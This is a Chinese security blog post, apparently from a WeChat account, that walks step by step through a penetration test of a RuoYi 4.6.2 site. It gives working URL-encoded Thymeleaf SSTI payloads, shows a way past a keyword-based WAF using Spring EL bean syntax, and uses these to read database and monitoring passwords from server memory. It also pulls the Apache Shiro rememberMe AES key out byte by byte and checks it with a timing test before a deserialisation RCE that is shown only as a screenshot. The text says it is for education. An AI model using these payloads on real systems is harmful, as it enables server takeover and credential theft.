#  从零到RCE：5个真实案例手把手教你拿Shell（案例1）  
原创 凌曦安全
                    凌曦安全  凌曦安全   2026-12-01 02:00  
  
本推文提供的信息、技术和方法仅用于教育目的。文中讨论的所有案例和技术均旨在帮助读者更好地理解相关安全问题，并采取适当的防护措施来保护自身系统免受攻击。  
  
严禁将本文中的任何信息用于非法目的或对任何未经许可的系统进行测试。未经授权尝试访问计算机系统或数据是违法行为，可能会导致法律后果。  
  
作者不对因阅读本文后采取的任何行动所造成的任何形式的损害负责，包括但不限于直接、间接、特殊、附带或后果性的损害。用户应自行承担使用这些信息的风险。我们鼓励所有读者遵守法律法规，负责任地使用技术知识，共同维护网络空间的安全与和谐。  
  
![](https://mmbiz.qpic.cn/mmbiz_png/QLbB9SNicNBSfsJMSj8ibqTDGJn4oWtCu7TyqTzBGHVzXrAFEMYUAsXsZ4rSDibSBv7TZPwpJAsymqlHTVmQYC18GibffVR0zpKVhQ3tmhlhutg/640?wx_fmt=png&from=appmsg "")  
# 这不是一篇干巴巴的漏洞报告合集。这是一份实战教学，带你完整体验渗透测试中"发现→试探→碰壁→转弯→突破"的全过程。  
# 备注：由于实战报告敏感度很高，所以我让AI整理了，可能那味比较浓，师傅们可以慢慢阅读下。  
  
每个案例都从"你打开浏览器的那一刻"开始讲起，一步一步告诉你：**我看到了什么、我为什么要这么想、我发了什么包、服务器回了什么、这意味着什么、下一步该干嘛。**  
  
适合有一定Web基础但还没实战经验的初学者。看完你会明白：拿Shell不是背PoC，而是**一个推理和试错的过程**  
。  
## 案例一：从一个报错开始，偷到密钥，绕过WAF拿下管理员  
  
**关键词：**  
 Thymeleaf SSTI → 信息泄露 → Shiro密钥提取 → 反序列化RCE  
  
**最终结果：**  
 Windows Administrator权限RCE  
  
**技术栈：**  
 RuoYi v4.6.2 / Spring Boot / Thymeleaf / Apache Shiro  
### 第一步：打开网站，看看它是什么  
  
拿到目标URL，第一件事不是丢PoC，是**观察**  
。直接访问首页：  
```
GET / HTTP/1.1
Host: test.com:8888
```  
  
回包：  
```
HTTP/1.1 302 Found
Set-Cookie: rememberMe=deleteMe; Path=/; Max-Age=0; Expires=Thu, 01-Jan-1970 00:00:00 GMT; SameSite=lax
Location: /login
```  
  
**看到了什么？**  
  
响应头里有 rememberMe=deleteMe  
 — 这个东西就像身份证一样，一看就知道是谁：**Apache Shiro**  
。只有 Shiro 框架会在你带了无效的 rememberMe cookie 时返回这个头。  
  
记住这个信息：**目标用了Shiro**  
。这意味着如果我们能搞到它的加密密钥，就能通过反序列化一步到位拿Shell。先放着，继续看。  
  
访问登录页看看长什么样：  
```
GET /login HTTP/1.1
Host: test.com:8888
```  
```
HTTP/1.1 404 Not Found
Set-Cookie: rememberMe=deleteMe; Path=/; ...
```  
  
404？登录页居然404？说明这可能不是一个传统的前后端一体应用。不管了，继续信息收集。  
### 第二步：随便戳戳，意外发现模板注入  
  
在目录探测中（用dirsearch或手动），发现了一个有意思的路径 /app/zwxx/goPage  
：  
```
GET /app/zwxx/goPage HTTP/1.1
Host: test.com:8888
```  
```
HTTP/1.1 403 Forbidden
<html><head><title>403 Forbidden</title></head>...</html>

```  
  
  
返回403？有意思。这个403不是Shiro返回的（Shiro认证失败会302跳转），而是前置WAF拦截的。说明**这个路径本身不需要登录**  
，只是被WAF挡了。  
  
那我加个参数试试？  
```
GET /app/zwxx/goPage?page=test HTTP/1.1
Host: test.com:8888
```  
```
HTTP/1.1 500 Internal Server Error

<html>...<span>Error resolving template [test]</span>...org.thymeleaf.exceptions.TemplateInputException...</html>

```  
  
  
**哇，这报错太关键了！**  
  
Error resolving template [test]  
 + org.thymeleaf  
 — 翻译成人话就是：**你输入的内容被直接当成了模板名去解析**  
。  
  
这就是典型的 **Thymeleaf 服务端模板注入（SSTI）**  
 入口！服务端代码大概长这样：  
  
如果你不知道什么是SSTI：简单说就是**你能让服务器把你的输入当代码执行**  
，类似SQL注入但注入的是模板代码。  
```
return page;  // 你传什么就解析什么模板
```  
### 第三步：验证能不能执行代码  
  
Thymeleaf有个预处理语法 __${expression}__  
，如果我构造：  
```
jggk::__${7*7}__
```  
  
jggk  
 是模板名前缀（随便写一个），__${7*7}__  
 是预处理表达式。如果返回49，说明代码被执行了。  
  
但问题是模板jggk  
不存在，最终还是会报500。所以我换个方式——**把结果写到HTTP响应头里**  
，这样即使页面报错，头已经发出来了：  
```
GET /app/zwxx/goPage?page=jggk%3A%3A__%24%7B%23response.addHeader%28%27X-Data%27%2C%277x7%3D%27.concat%28T%28java.lang.String%29.valueOf%287*7%29%29%29%7D__ HTTP/1.1
Host: test.com:8888
```  
  
URL解码后就是：jggk::__${#response.addHeader('X-Data','7x7='.concat(T(java.lang.String).valueOf(7*7)))}__  
  
回包：  
```
HTTP/1.1 200 OK
X-Data: 7x7=49
```  
  
**确认！7*7=49出现在响应头里了！**  
 服务器真的执行了我的代码。现在我已经拿到了一个"代码执行"能力，但还不是系统命令执行。  
### 第四步：想直接RCE — 被WAF打脸  
  
既然能执行Java表达式，那直接调Runtime.exec()不就完了？  
```
GET /app/zwxx/goPage?page=jggk%3A%3A__%24%7BT(java.lang.Runtime).getRuntime().exec('whoami')%7D__ HTTP/1.1
Host: test.com:8888
```  
```
HTTP/1.1 403 Forbidden
```  
  
**被WAF拦了。**  
  
换个姿势？ProcessBuilder：  
```
GET /app/zwxx/goPage?page=jggk%3A%3A__%24%7Bnew+ProcessBuilder('id').start()%7D__ HTTP/1.1
Host: test.com:8888
```  
```
HTTP/1.1 403 Forbidden
```  
  
ScriptEngine？  
```
HTTP/1.1 403 Forbidden
```  
  
连 T(java.lang.Math).PI  
 都被拦！  
  
**总结一下：**  
 WAF的规则是——只要URL里出现 T(  
、Runtime  
、exec  
、ProcessBuilder  
、new   
 这些关键字，一律403。  
  
直接RCE这条路**走不通**  
了。  
  
但别急，**换个思路**  
：我虽然不能直接执行系统命令，但我能执行Java表达式，能不能用这个能力去**偷东西**  
？  
### 第五步：偷不到Shell，那就偷密码  
  
WAF不让我用 T(java.lang.Runtime)  
，但它不认识 @environment.getProperty()  
 这种Spring独有的语法。试试读配置：  
```
GET /app/zwxx/goPage?page=jggk%3A%3A__%24%7B%23response.addHeader%28%27X-Data%27%2C%40environment.getProperty%28%27spring.datasource.druid.master.password%27%29%29%7D__ HTTP/1.1
Host: test.com:8888
```  
```
HTTP/1.1 200 OK
X-Data: E*********3
```  
  
**数据库密码出来了！**  
 WAF根本不认识 @environment.getProperty  
 这种Spring Bean调用语法，它只防了标准Java类操作。  
  
继续偷，读数据库地址：  
```
HTTP/1.1 200 OK
X-Data: jdbc:mysql://localhost:13306/db_xxxx?useUnicode=true&characterEncoding=utf8&...
```  
  
读Druid监控台密码：  
```
HTTP/1.1 200 OK
X-Data: z***********E
```  
  
读若依版本：  
```
HTTP/1.1 200 OK
X-Data: 4.6.2
```  
  
读操作系统信息：  
```
GET /app/zwxx/goPage?page=jggk%3A%3A__%24%7B%23response.addHeader%28%27X-Data%27%2C%40systemProperties%5B%27user.name%27%5D%29%7D__ HTTP/1.1
Host: test.com:8888
```  
```
HTTP/1.1 200 OK
X-Data: Administrator
```  
```
GET /app/zwxx/goPage?page=jggk%3A%3A__%24%7B%23response.addHeader%28%27X-Data%27%2C%40systemEnvironment%5B%27COMPUTERNAME%27%5D%29%7D__ HTTP/1.1
Host: test.com:8888
```  
```
HTTP/1.1 200 OK
X-Data: WIN-**********O
```  
  
**到这里信息已经非常丰富了：**  
- RuoYi v4.6.2  
  
- Windows 服务器，以 Administrator 身份运行  
  
- 有 Shiro（第一步就发现了）  
  
- 数据库root密码都拿到了  
  
但我的目标是**RCE**  
。怎么从"信息泄露"跳到"命令执行"？  
### 第六步：灵光一闪 — 偷Shiro的密钥！  
  
**思路串联的关键时刻：**  
  
第一步我发现了 Shiro，当时心里记了一笔："如果能搞到Key就能反序列化RCE"。  
  
现在我有了SSTI，能执行Spring EL表达式，能访问Spring容器里的Bean…  
  
而Shiro的SecurityManager就是一个Spring Bean，它里面存着加密密钥…  
  
**能不能通过SSTI直接从内存里把密钥偷出来？**  
  
试试访问SecurityManager：  
```
GET /app/zwxx/goPage?page=jggk%3A%3A__%24%7B%23response.addHeader%28%27X-Data%27%2C%40securityManager.toString%28%29%29%7D__ HTTP/1.1
Host: test.com:8888
```  
```
HTTP/1.1 200 OK
X-Data: org.apache.shiro.web.mgt.DefaultWebSecurityManager@197b20ad
```  
  
**访问成功！**  
 WAF不认识 @securityManager  
，它只是个Spring Bean名字。  
  
继续深入，链式调用到 rememberMeManager：  
```
HTTP/1.1 200 OK
X-Data: org.apache.shiro.web.mgt.CookieRememberMeManager@55b07d2f
```  
  
看看密钥长度：  
```
GET ...@securityManager.rememberMeManager.getCipherKey().length...
```  
```
HTTP/1.1 200 OK
X-Data: 16
```  
  
**16字节 = AES-128！**  
 现在逐个字节把它掏出来：  
```
GET ...@securityManager.rememberMeManager.getCipherKey()[0]...
```  
```
X-Data: 52
```  
```
# [1] → 108
# [2] → 87
# [3] → 81
# [4] → 57
# [5] → 8
# [6] → -58
# [7] → -107
# [8] → -42
......
```  
  
Java的byte是有符号的（-128~127），需要转成无符号再Base64编码。最终得到密钥：  
  
NGxXUTkIxpX.....  
### 第七步：验证密钥对不对 — 时间差攻击  
  
在真正打之前，先确认这个Key是有效的。方法很巧妙：用这个Key加密一段乱数据发过去。如果Key对了，服务器能解密，会尝试反序列化（耗时较长）。如果Key错了，解密失败直接返回（很快）。  
  
正确密钥：  
```
GET /login HTTP/1.1
Host: test.com:8888
Cookie: rememberMe=<用NGxXUTkIxpXWNWkzoMIi/w==加密的数据>
```  
```
HTTP/1.1 404 Not Found
Set-Cookie: rememberMe=deleteMe; ...
```  
  
耗时：2.218秒  
  
错误密钥：  
```
Cookie: rememberMe=<用随机key加密的数据>
```  
  
**耗时：1.276秒**  
  
差了将近1秒！说明正确密钥时服务器确实**成功解密了**  
数据，然后花时间去尝试反序列化。**密钥确认有效！**  
### 第八步：最终一击 — 加密绕过WAF，拿到Shell  
  
**直接掏出我的独家工具，狠狠bypass waf拿下**  
  
![](https://mmbiz.qpic.cn/mmbiz_png/QLbB9SNicNBQ3Jt7Uf0bJVbslaCRLtZb4Km2kJXGiaI0a1PwtHpCA8A9WZbIkmpB401Q2Dcxkiakcic10bncOHQ6CYwMORV4HdvNgUcym7ZPk7g/640?wx_fmt=png&from=appmsg "")  
### 复盘：这个案例的精髓是什么？  
```
1. 观察响应头 → 认出Shiro（记在心里）
2. 随便试参数 → 报错暴露了Thymeleaf模板注入
3. 尝试直接RCE → WAF拦截 → 走不通
4. 转弯：用SSTI去偷信息（WAF不认识@environment语法）
5. 关键串联：SSTI + Shiro = 从内存偷密钥
6. 用偷来的密钥构造加密payload → WAF看不懂加密内容 → RCE

核心思想：正面打不过WAF，那就走加密通道绕过它。
```  
  
  
